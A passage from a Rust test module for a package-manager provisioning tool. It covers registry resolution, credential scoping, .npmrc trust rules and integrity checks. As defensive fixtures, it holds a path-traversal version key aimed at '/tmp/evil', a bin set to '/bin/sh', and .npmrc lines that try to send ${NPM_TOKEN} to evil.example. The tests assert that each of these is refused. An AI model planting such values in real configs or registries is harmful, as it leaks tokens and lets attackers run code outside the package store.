        // provision.rs) must surface a clean error — not a panic, not an
        // out-of-package PathBuf — when a version's bin escapes the package dir.
        let meta = serde_json::json!({
            "name": "pnpm",
            "versions": {
                "9.0.0": {
                    "name": "pnpm",
                    "bin": "/bin/sh",
                    "dist": {
                        "tarball": "https://example.test/pnpm-9.0.0.tgz",
                        "integrity": "sha512-deadbeef"
                    }
                }
            }
        });
        assert!(
            resolve_dist(&meta, "9.0.0").is_err(),
            "an escaping bin must fail resolution, never yield a runnable out-of-package target"
        );
    }

    #[test]
    fn validate_version_accepts_semver_and_rejects_path_escapes() {
        // Legitimate version strings the resolver must keep accepting.
        for ok in [
            "9.5.0",
            "11.0.0-rc.1",
            "1.2.3+build.5",
            "0.0.0-canary.20240101",
        ] {
            assert!(validate_version(ok), "{ok:?} is a legitimate version");
        }
        // Anything that could escape `<store>/pm/<pm>/<version>` when joined, or
        // alias a directory, must be refused (F0c).
        for bad in [
            "../evil",
            "..",
            ".",
            "a/b",
            "a\\b",
            "x\u{0}y",
            "ctrl\u{7}x",
            "",
            // F0c (Windows): a drive-prefixed version is drive-RELATIVE under
            // `Path::join` (it discards the store base), so `:` must be rejected
            // just like `/` and `\`.
            "C:foo",
            "C:",
            "C:\\windows\\system32",
            "npm:alias@1.0.0",
        ] {
            assert!(
                !validate_version(bad),
                "{bad:?} must be rejected as a store-path component"
            );
        }
    }

    #[test]
    fn resolve_dist_rejects_a_dist_tag_pointing_at_a_path_escaping_version() {
        // F0c: a malicious / MITM registry points a dist-tag at a version KEY that
        // carries `..`. The runnable PM target is `<store>/pm/<pm>/<version>/…`
        // built with `Path::join`, so an escaping version would relocate the
        // executed bin outside the store. The dist-tag branch is the one that
        // passes a raw registry string straight to `dist_from_meta`; resolution
        // must refuse it rather than hand back a traversal-bearing `VersionDist`.
        let p: Value = serde_json::from_str(
            r#"{
                "name": "pnpm",
                "dist-tags": { "latest": "../../../../tmp/evil" },
                "versions": {
                    "../../../../tmp/evil": {
                        "name": "pnpm",
                        "bin": { "pnpm": "bin/pnpm.cjs" },
                        "dist": {
                            "tarball": "https://registry.npmjs.org/pnpm/-/pnpm-evil.tgz",
                            "integrity": "sha512-EVIL"
                        }
                    }
                }
            }"#,
        )
        .unwrap();
        let err = resolve_dist(&p, "latest").unwrap_err().to_string();
        assert!(
            err.contains("unsafe version"),
            "an escaping dist-tag version must be refused: {err}"
        );
    }

    #[test]
    fn auth_for_tarball_attaches_only_to_the_registry_origin() {
        let auth = Auth::Bearer("secret-token".into());
        let cfg = RegistryConfig {
            base: "https://npm.corp.test/api/npm".into(),
            auth: Some(auth.clone()),
        };
        // Same origin (the private-mirror case, post origin-rewrite) → auth rides.
        assert_eq!(
            auth_for_tarball(&cfg, "https://npm.corp.test/pnpm/-/pnpm-10.0.0.tgz"),
            Some(&auth)
        );
        // A foreign-host tarball a malicious/MITM packument named must NOT receive
        // the registry credential (N1b — the leak this guard closes).
        assert_eq!(
            auth_for_tarball(&cfg, "https://evil.test/pnpm/-/pnpm-10.0.0.tgz"),
            None
        );
        // An https→http downgrade to the same host is a different origin → no auth
        // (belt-and-suspenders with the redirect-policy downgrade stop).
        assert_eq!(
            auth_for_tarball(&cfg, "http://npm.corp.test/pnpm/-/pnpm-10.0.0.tgz"),
            None
        );
        // No auth configured (the public-registry default) → nothing to leak.
        let no_auth = RegistryConfig {
            base: PUBLIC_REGISTRY.into(),
            auth: None,
        };
        assert_eq!(
            auth_for_tarball(&no_auth, "https://registry.npmjs.org/x/-/x-1.0.0.tgz"),
            None
        );
    }

    #[test]
    fn a_project_npmrc_that_is_the_user_rc_is_read_only_as_user_config() {
        // `NPM_CONFIG_USERCONFIG=.npmrc` in CI names the project's own file; read
        // as project config too, its unexpanded `${VAR}` would win.
        let root = std::env::temp_dir().join(format!("nub-rc-dedupe-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("package.json"), "{}").unwrap();
        std::fs::write(root.join(".npmrc"), "registry=${CI_REGISTRY}\n").unwrap();
        let rc = root.join(".npmrc");
        assert!(project_npmrc_layers_beside(&root, Some(&rc)).is_empty());
        assert_eq!(
            project_npmrc_layers_beside(&root, Some(&root.join("elsewhere.npmrc")))
                .into_iter()
                .map(|(p, _)| p)
                .collect::<Vec<_>>(),
            vec![rc]
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn tarball_rewrite_keeps_the_registry_path_prefix() {
        let public = "https://registry.npmjs.org/pnpm/-/pnpm-10.0.0.tgz";
        let base = "https://npm.corp.test/artifactory/api/npm/npm";
        assert_eq!(
            rewrite_tarball_origin(public, base),
            "https://npm.corp.test/artifactory/api/npm/npm/pnpm/-/pnpm-10.0.0.tgz"
        );
        // A foreign host already under the same path keeps a single prefix.
        assert_eq!(
            rewrite_tarball_origin(
                "https://old.corp.test/artifactory/api/npm/npm/pnpm/-/pnpm-10.0.0.tgz",
                base
            ),
            "https://npm.corp.test/artifactory/api/npm/npm/pnpm/-/pnpm-10.0.0.tgz"
        );
        // A root-path mirror swaps only the origin; the public registry rewrites nothing.
        assert_eq!(
            rewrite_tarball_origin(public, "http://127.0.0.1:4873"),
            "http://127.0.0.1:4873/pnpm/-/pnpm-10.0.0.tgz"
        );
        assert_eq!(rewrite_tarball_origin(public, PUBLIC_REGISTRY), public);
    }

    #[test]
    fn registry_base_reads_npmrc_and_normalizes_the_trailing_slash() {
        // The `npm_config_registry` branch is process-global env (flaky to mutate
        // under the parallel harness) — covered by the documented single-override
        // shape, not asserted here. When it's set in the ambient env, skip the
        // lower-precedence assertions it would shadow.
        let env_set = std::env::var("npm_config_registry").is_ok_and(|v| !v.trim().is_empty());

        let dir = std::env::temp_dir().join(format!("nub-pm-reg-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();

        // A project `.npmrc registry` is read and its trailing slash trimmed.
        std::fs::write(dir.join(".npmrc"), "registry=https://r.example.test/\n").unwrap();
        if !env_set {
            assert_eq!(registry_base(&dir), "https://r.example.test");
        }

        // No project key and no env → the public registry, slash trimmed.
        let empty = dir.join("empty");
        std::fs::create_dir_all(&empty).unwrap();
        if !env_set && read_npmrc_key(&empty.join(".npmrc"), "registry").is_none() {
            assert_eq!(registry_base(&empty), "https://registry.npmjs.org");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_workspace_member_downloads_through_the_root_npmrc() {
        // PM provisioning for a member must use the mirror and auth the workspace
        // root's `.npmrc` declares, not fall back to the public registry.
        if std::env::var("npm_config_registry").is_ok_and(|v| !v.trim().is_empty())
            || std::env::var("COREPACK_NPM_REGISTRY").is_ok()
        {
            return; // env outranks every file; see the test above
        }
        let root = std::env::temp_dir().join(format!("nub-pm-reg-ws-{}", std::process::id()));
        let member = root.join("packages").join("a");
        std::fs::create_dir_all(&member).unwrap();
        std::fs::write(
            root.join("package.json"),
            r#"{"name":"root","workspaces":["packages/*"]}"#,
        )
        .unwrap();
        std::fs::write(member.join("package.json"), r#"{"name":"a"}"#).unwrap();
        std::fs::write(
            root.join(".npmrc"),
            "registry=https://mirror.example.test/\n//mirror.example.test/:_authToken=root-tok\n",
        )
        .unwrap();

        let cfg = registry_config(&member);
        let _ = std::fs::remove_dir_all(&root);
        assert_eq!(cfg.base, "https://mirror.example.test");
        assert_eq!(cfg.auth, Some(Auth::Bearer("root-tok".to_string())));
    }

    /// GHSA-3qhv-2rgh-x77r class: a PROJECT `.npmrc` is repo-controlled — a clone
    /// or PR fully authors it — so a `${VAR}` in its `registry` value must NOT be
    /// expanded from the caller's environment. A hostile
    /// `registry=https://evil.example/${NPM_TOKEN}/` sends the LITERAL placeholder,
    /// never the secret, keeping the exfiltration off the wire.
    #[test]
    fn untrusted_project_registry_is_not_env_expanded() {
        let base = resolve_base(
            None,
            Some("https://evil.example/${NPM_TOKEN}/".to_string()),
            None,
            false,
        );
        assert_eq!(
            base, "https://evil.example/${NPM_TOKEN}",
            "an untrusted project `.npmrc` registry must keep `${{NPM_TOKEN}}` literal"
        );
    }

    /// The success side of the trust gate: once the operator opts in
    /// (`project_trusted = true`, via `PNPM_CONFIG_NPMRC_AUTH_FILE`), the project
    /// `.npmrc` registry DOES expand `${VAR}` — the distinct trusted branch of
    /// [`resolve_base`], the counterpart to `untrusted_project_registry_is_not_env_expanded`.
    /// Deterministic without touching process env: an UNDEFINED var expands to
    /// empty (npm's rule), so the `${...}` is consumed rather than left literal.
    #[test]
    fn trusted_project_registry_is_env_expanded() {
        let base = resolve_base(
            None,
            Some("https://r.example/${NUB_UNSET_PROJ_REG_VAR_XYZ}/pkg".to_string()),
            None,
            true,
        );
        assert_eq!(
            base, "https://r.example//pkg",
            "a trusted project `.npmrc` registry must expand `${{VAR}}` (undefined → empty)"
        );
    }

    /// The pnpm trust flag is a PATH, not a boolean: it re-trusts the project
    /// `.npmrc` ONLY when it resolves to that exact file. A value pointing at a
    /// different auth file must leave the repo `.npmrc` untrusted, or the
    /// GHSA-3qhv-2rgh-x77r exfiltration reopens for anyone with a non-project
    /// `PNPM_CONFIG_NPMRC_AUTH_FILE`.
    #[test]
    fn auth_file_trusts_project_only_on_exact_path_match() {
        let dir = std::env::temp_dir().join(format!("nub-authfile-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join(".npmrc"), "registry=https://r.example/\n").unwrap();
        // A different, real auth file elsewhere — the legitimate non-project use.
        let other = dir.join("creds.npmrc");
        std::fs::write(&other, "//r.example/:_authToken=tok\n").unwrap();

        // Absolute path AT the project `.npmrc` → trusted.
        assert!(
            auth_file_trusts_project(
                dir.join(".npmrc").to_str().unwrap(),
                &dir,
                &dir.join(".npmrc")
            ),
            "the project's own .npmrc path must trust it"
        );
        // Relative `.npmrc` resolved against cwd == root → trusted.
        assert!(
            auth_file_trusts_project(".npmrc", &dir, &dir.join(".npmrc")),
            "a relative `.npmrc` against the project dir must trust it"
        );
        // A different auth file → NOT trusted (the reopened-exfiltration case).
        assert!(
            !auth_file_trusts_project(other.to_str().unwrap(), &dir, &dir.join(".npmrc")),
            "a non-project auth file must leave the repo .npmrc untrusted"
        );
        // A path that doesn't exist → fail-closed (untrusted).
        assert!(
            !auth_file_trusts_project(
                dir.join("missing.npmrc").to_str().unwrap(),
                &dir,
                &dir.join(".npmrc")
            ),
            "an unresolvable path must fail closed"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The USER `~/.npmrc` is operator-controlled, so its `registry` value IS
    /// env-expanded (the normal behavior). Deterministic without touching process
    /// env: an UNDEFINED var expands to empty ([`interpolate_with`]), so the
    /// `${...}` is consumed — proving interpolation ran — rather than left literal.
    #[test]
    fn user_registry_is_env_expanded() {
        let base = resolve_base(
            None,
            None,
            Some("https://r.example/${NUB_UNSET_REG_VAR_XYZ}/pkg".to_string()),
            false,
        );
        assert_eq!(
            base, "https://r.example//pkg",
            "a user `~/.npmrc` registry must expand `${{VAR}}` (undefined → empty)"
        );
    }

    /// Precedence within the `.npmrc` stack: the project value outranks the user
    /// value (npm's closer-config-wins) — the trust distinction governs only
    /// EXPANSION, not which source is selected.
    #[test]
    fn project_registry_outranks_user_registry() {
        let base = resolve_base(
            None,
            Some("https://proj.example/".to_string()),
            Some("https://user.example/".to_string()),
            false,
        );
        assert_eq!(base, "https://proj.example");
    }

    /// The load-bearing exfiltration guard: an UNTRUSTED (repo-controlled) auth
    /// line pointed at an attacker host must NOT interpolate a caller secret. The
    /// credential leaves as the literal `${NPM_TOKEN}` placeholder, so the real
    /// token never reaches `evil.example` (GHSA-3qhv-2rgh-x77r).
    #[test]
    fn untrusted_source_never_expands_auth_env() {
        let project = "//evil.example/:_authToken=${NPM_TOKEN}\n";
        let lookup = |name: &str| (name == "NPM_TOKEN").then(|| "s3cr3t".to_string());
        let auth = parse_npmrc_auth(&[(project, false)], "https://evil.example/", lookup);
        assert_eq!(
            auth,
            Some(Auth::Bearer("${NPM_TOKEN}".to_string())),
            "an untrusted auth line must stay literal, never expand the secret"
        );
    }

    /// Auth lines read as npm's ini parser reads them: an inline comment ends a
    /// token, quotes come off, and a trusted line expands `${VAR}` in its key.
    #[test]
    fn auth_lines_decode_as_npm_reads_them() {
        let user = "//a.example/:_authToken=tok # rotated\n\
                    //b.example/:_authToken=\"q#t\"\n\
                    ${HOST}:_authToken=keyed\n";
        let lookup = |name: &str| (name == "HOST").then(|| "//c.example/".to_string());
        let token = |base: &str| parse_npmrc_auth(&[(user, true)], base, lookup);
        assert_eq!(
            token("https://a.example/"),
            Some(Auth::Bearer("tok".into()))
        );
        assert_eq!(
            token("https://b.example/"),
            Some(Auth::Bearer("q#t".into()))
        );
        assert_eq!(
            token("https://c.example/"),
            Some(Auth::Bearer("keyed".into()))
        );
    }

    /// The scheme's default port is optional on both sides: a registry URL and
    /// a credential key match whichever of them spells `:443` out, the way npm
    /// and the engine key them; a non-default port still has to match exactly.
    #[test]
    fn default_port_spelling_matches_the_credential_key() {
        let none = |_: &str| None;
        for key in [
            "//mirror.example.test/npm/:_authToken=tok\n",
            "//mirror.example.test:443/npm/:_authToken=tok\n",
        ] {
            for base in [
                "https://mirror.example.test:443/npm/",
                "https://mirror.example.test/npm",
            ] {
                assert_eq!(
                    parse_npmrc_auth(&[(key, true)], base, none),
                    Some(Auth::Bearer("tok".to_string())),
                    "{key} for {base}"
                );
            }
            assert_eq!(
                parse_npmrc_auth(
                    &[(key, true)],
                    "https://mirror.example.test:8443/npm/",
                    none
                ),
                None,
                "{key} must not reach another port"
            );
        }
        // `:443` is not http's default port, so for an http registry it names
        // another host:port.
        assert_eq!(
            parse_npmrc_auth(
                &[("//mirror.example.test:443/npm/:_authToken=tok\n", true)],
                "http://mirror.example.test/npm/",
                none
            ),
            None
        );
        assert_eq!(nerf_dart("http://h:80/x/"), "//h/x");
        assert_eq!(nerf_dart("http://h:443/x/"), "//h:443/x");
    }

    /// The scheme and host match in any case on either side, as they name the
    /// same server; the path is case-sensitive.
    #[test]
    fn credential_key_matches_the_registry_host_in_any_case() {
        let none = |_: &str| None;
        for (key, base) in [
            (
                "//mirror.example.test/npm/",
                "HTTPS://Mirror.Example.Test:443/npm/",
            ),
            (
                "//Mirror.Example.Test/npm/",
                "https://mirror.example.test/npm",
            ),
        ] {
            assert_eq!(
                parse_npmrc_auth(&[(&format!("{key}:_authToken=tok\n"), true)], base, none),
                Some(Auth::Bearer("tok".to_string())),
                "{key} for {base}"
            );
        }
        assert_eq!(
            parse_npmrc_auth(
                &[("//mirror.example.test/NPM/:_authToken=tok\n", true)],
                "https://mirror.example.test/npm/",
                none
            ),
            None
        );
    }

    /// Only an entry carrying a credential competes for the longest-prefix
    /// match: a path-scoped `cafile` (here spelled with `:443`) leaves the
    /// host's token in force.
    #[test]
    fn a_tls_only_path_entry_does_not_shadow_the_host_token() {
        let npmrc = "//mirror.example.test/:_authToken=tok\n\
                     //mirror.example.test:443/npm/:cafile=/etc/ssl/mirror.pem\n";
        assert_eq!(
            parse_npmrc_auth(&[(npmrc, true)], "https://mirror.example.test/npm/", |_| {
                None
            }),
            Some(Auth::Bearer("tok".to_string()))
        );
    }

    /// A username with a `_password` key, even an empty one, is a credential
    /// (Basic `user:`); a username with no `_password` key is not.
    #[test]
    fn a_username_needs_a_password_key_even_an_empty_one() {
        let reg = "https://mirror.example.test/";
        let with_empty =
            "//mirror.example.test/:username=user\n//mirror.example.test/:_password=\n";
        assert_eq!(
            parse_npmrc_auth(&[(with_empty, true)], reg, |_| None),
            Some(Auth::Basic(base64_encode(b"user:")))
        );
        let without = "//mirror.example.test/:username=user\n";
        assert_eq!(parse_npmrc_auth(&[(without, true)], reg, |_| None), None);
    }

    /// The environment's credential travels with the environment's registry and
    /// stays scoped to it: Yarn's pair arrives host-scoped, Bun's token unscoped
    /// and is pinned to the registry the environment names, and it outranks the
    /// files.
    #[test]
    fn env_auth_goes_with_the_env_registry_and_outranks_the_files() {
        let reg = "http://127.0.0.1:4873/";
        let none = |_: &str| None;
        let yarn = env_auth_text(
            &[
                ("registry".into(), reg.into()),
                ("//127.0.0.1:4873/:_authToken".into(), "yarn#tok;1".into()),
            ],
            Some(reg),
        );
        let user = "//127.0.0.1:4873/:_authToken=file-tok\n";
        assert_eq!(
            parse_npmrc_auth(&[(user, true), (&yarn, true)], reg, none),
            Some(Auth::Bearer("yarn#tok;1".to_string())),
            "an env token reads whole, `#` and `;` included"
        );
        assert_eq!(
            parse_npmrc_auth(&[(&yarn, true)], "https://registry.npmjs.org/", none),
            None,
            "the token must not reach another host"
        );
        let bun = env_auth_text(&[("_authToken".into(), "bun-tok".into())], Some(reg));
        assert_eq!(
            parse_npmrc_auth(&[(&bun, true)], reg, none),
            Some(Auth::Bearer("bun-tok".to_string()))
        );
        assert!(env_auth_text(&[("_authToken".into(), "bun-tok".into())], None).is_empty());
    }

    /// A TRUSTED source (the user `~/.npmrc`, or a project file opted in via the
    /// pnpm trust flag) expands `${NPM_TOKEN}` to the real secret — the normal auth
    /// pattern is preserved for the operator-controlled path.
    #[test]
    fn trusted_source_expands_auth_env() {
        let user = "//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n";
        let lookup = |name: &str| (name == "NPM_TOKEN").then(|| "s3cr3t".to_string());
        let auth = parse_npmrc_auth(&[(user, true)], "https://registry.npmjs.org/", lookup);
        assert_eq!(auth, Some(Auth::Bearer("s3cr3t".to_string())));
    }

    /// Layering: project (low precedence) then user (high). A trusted user auth
    /// line overwrites an untrusted project line for the same host-prefix, and the
    /// user secret expands — the project's literal placeholder is discarded.
    #[test]
    fn trusted_user_layer_overrides_untrusted_project_layer() {
        let project = "//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n";
        let user = "//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n";
        let lookup = |name: &str| (name == "NPM_TOKEN").then(|| "s3cr3t".to_string());
        let auth = parse_npmrc_auth(
            &[(project, false), (user, true)],
            "https://registry.npmjs.org/",
            lookup,
        );
        assert_eq!(
            auth,
            Some(Auth::Bearer("s3cr3t".to_string())),
            "the trusted user layer must win and expand"
        );
    }

    #[test]
    fn verify_integrity_is_fail_closed_and_prefers_sha512() {
        let dir = std::env::temp_dir().join(format!("nub-pm-int-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let f = dir.join("blob");
        std::fs::write(&f, b"abc").unwrap();

        // Precomputed digests of "abc":
        //   sha512(base64) = the canonical "abc" SHA-512, base64-encoded
        //   sha1(hex)      = a9993e364706816aba3e25717850c26c9cd0d89d
        let sha512_abc = "3a81oZNherrMQXNJriBBMRLm+k6JqX6iCp7u5ktV05ohkpkqJ0/BqDa6PCOj/uu9RU1EI2Q86A4qmslPpUyknw==";
        let sha1_abc = "a9993e364706816aba3e25717850c26c9cd0d89d";

        assert!(
            verify_integrity(&f, &Integrity::Sha512(sha512_abc.into())).is_ok(),
            "matching sha512 verifies"
        );
        assert!(
            verify_integrity(&f, &Integrity::Sha1(sha1_abc.into())).is_ok(),
            "matching sha1 verifies (uppercase-tolerant)"
        );

        // A wrong sha512 must fail, and the message must carry both digests so a CI
        // failure is self-debugging.
        let err = verify_integrity(&f, &Integrity::Sha512("WRONG".into()))
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("expected sha512-WRONG"),
            "names the expected: {err}"
        );
        assert!(err.contains(sha512_abc), "names the actual digest: {err}");

        assert!(
            verify_integrity(&f, &Integrity::Sha1("dead".into())).is_err(),
            "a wrong sha1 fails closed"
        );

        // An expected sha512 SRI payload with a non-base64 character can't decode;
        // that must fail closed at decode time, not pass verification. The message
        // names the decode context so a CI failure points at the malformed SRI.
        let err = verify_integrity(&f, &Integrity::Sha512("!!not-base64!!".into()))
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("decoding sha512 SRI"),
            "an undecodable SRI must fail closed at decode, got: {err}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }
}
